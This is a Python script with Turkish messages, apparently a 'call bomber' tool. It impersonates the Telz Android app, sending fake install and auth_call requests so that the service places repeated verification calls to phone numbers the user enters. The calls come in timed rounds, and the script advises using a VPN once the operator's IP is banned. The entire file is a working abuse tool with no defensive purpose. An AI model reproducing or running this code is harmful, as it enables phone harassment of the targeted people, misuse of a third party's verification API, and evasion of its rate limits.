import time
import random
import string
import uuid
import json
import requests
import os
from mechanize import Browser
from user_agent import generate_user_agent

os.system("clear")

print("""
            \x1b[1;32m_  __      \x1b[1;31mCall Boomber Tool         \x1b[1;32m_
           \x1b[1;32m| |/ /   ___   _ __     ___  __   __ (_)  ____
           | ' /   / _ \\ | '_ \\   / _ \\ \\ \\ / / | | |_  /
           | . \\  |  __/ | | | | |  __/  \\ V /  | |  / /
           |_|\\_\\  \\___| |_| |_|  \\___|   \\_/   |_| /___|
 \x1b[1;32m====================================================================""")

class CihazBilgisi:
    @staticmethod
    def uret():
        zaman_damgasi = round(time.time() * 1000)
        cihaz_id = ''.join(random.choices(string.ascii_lowercase + string.digits, k=16))
        cihaz_uuid = str(uuid.uuid4())
        return zaman_damgasi, cihaz_id, cihaz_uuid

class ApiIstemi:
    def __init__(self, temel_basliklar):
        self.basliklar = temel_basliklar

    def gonder(self, adres, veri):
        try:
            yanit = requests.post(adres, data=veri, headers=self.basliklar)
            return (yanit.ok and "ok" in yanit.text, yanit.text)
        except Exception as e:
            return (False, str(e))

class UygulamaKurucu:
    def __init__(self, telefon_numarasi, basliklar):
        self.telefon_numarasi = telefon_numarasi
        self.api_istemci = ApiIstemi(basliklar)
        self.kurulum_api = "https://api.telz.com/app/install"
        self.dogrulama_api = "https://api.telz.com/app/auth_call"

    def kur(self, tekrar_sayisi=2):
        ts, android_id, uid = CihazBilgisi.uret()
        kurulum_verisi = json.dumps({
            "android_id": android_id,
            "app_version": "17.5.17",
            "event": "install",
            "google_exists": "yes",
            "os": "android",
            "os_version": "9",
            "play_market": True,
            "ts": ts,
            "uuid": uid
        })
        for _ in range(tekrar_sayisi):
            basarili, _ = self.api_istemci.gonder(self.kurulum_api, kurulum_verisi)
            if basarili:
                self.dogrula(ts, android_id, uid)

    def dogrula(self, ts, android_id, uid):
        dogrulama_verisi = json.dumps({
            "android_id": android_id,
            "app_version": "17.5.17",
            "attempt": "0",
            "event": "auth_call",
            "lang": "ar",
            "os": "android",
            "os_version": "9",
            "phone": f"+{self.telefon_numarasi}",
            "ts": ts,
            "uuid": uid
        })
        basarili, yanit = self.api_istemci.gonder(self.dogrulama_api, dogrulama_verisi)
        if basarili:
            print(f"\x1b[1;32m\n[OK] +{self.telefon_numarasi} Numarasina Basarili Arama Gonderildi.")
        else:
            print(f"\x1b[1;31m\n[X] +{self.telefon_numarasi} Numarasina Arama Gonderilmedi : {yanit}")

def numaralari_isle(numaralar, tekrar):
    basliklar = {
        "User-Agent": "Telz-Android/17.5.17",
        "Content-Type": "application/json"
    }

    try:
        for tur in range(1, tekrar + 1):
            print(f"\n\x1b[1;36m[!] {tur}. Tur Basliyor ({tekrar} turdan)")
            for numara in numaralar:
                kurucu = UygulamaKurucu(numara, basliklar)
                kurucu.kur(tekrar_sayisi=1)
            if tur < tekrar:
                print(f"\x1b[1;33m[*] 60 Saniye Sonra Sonraki Tur...")
                time.sleep(60)
    except Exception as e:
        print("\x1b[1;31mIP Ban Yedin Vpn Acip Tekrar Dene!")

if __name__ == "__main__":

    print("""\x1b[1;33m[?] Nasil Kullanir : Coklu Gonderim Icin Numaralarin Arasina Virgul Koyarak Atin,
Tekli Gonderim Icin 1 Tane Numara Yazip Enterle.

Ornek :
- Tekli Gonderim : +905466781432
- Coklu Gonderim : +905466781432,+90541112233""")

    yazi = input("\n\x1b[1;35mNumara Gir : ")
    try:
        tekrar = int(input("\x1b[1;35mKac Kez Arama Gonderilsin : "))
    except ValueError:
        tekrar = 0

    numaralar = [num.strip().replace("+", "") for num in yazi.split(",") if num.strip().replace("+", "").isdigit()]

    if not numaralar or tekrar < 1:
        print("\x1b[1;31mEksik Veya Yanlis Tusladin!")
    else:
        print(f"\x1b[1;32m\nArama Gonderiliyor, {tekrar} Tur Boyunca Bomber Yapilacak...")
        numaralari_isle(numaralar, tekrar)
        print("\n\x1b[1;32mBomber Tamamlandi! Ctrl + C ile cikabilirsin.")


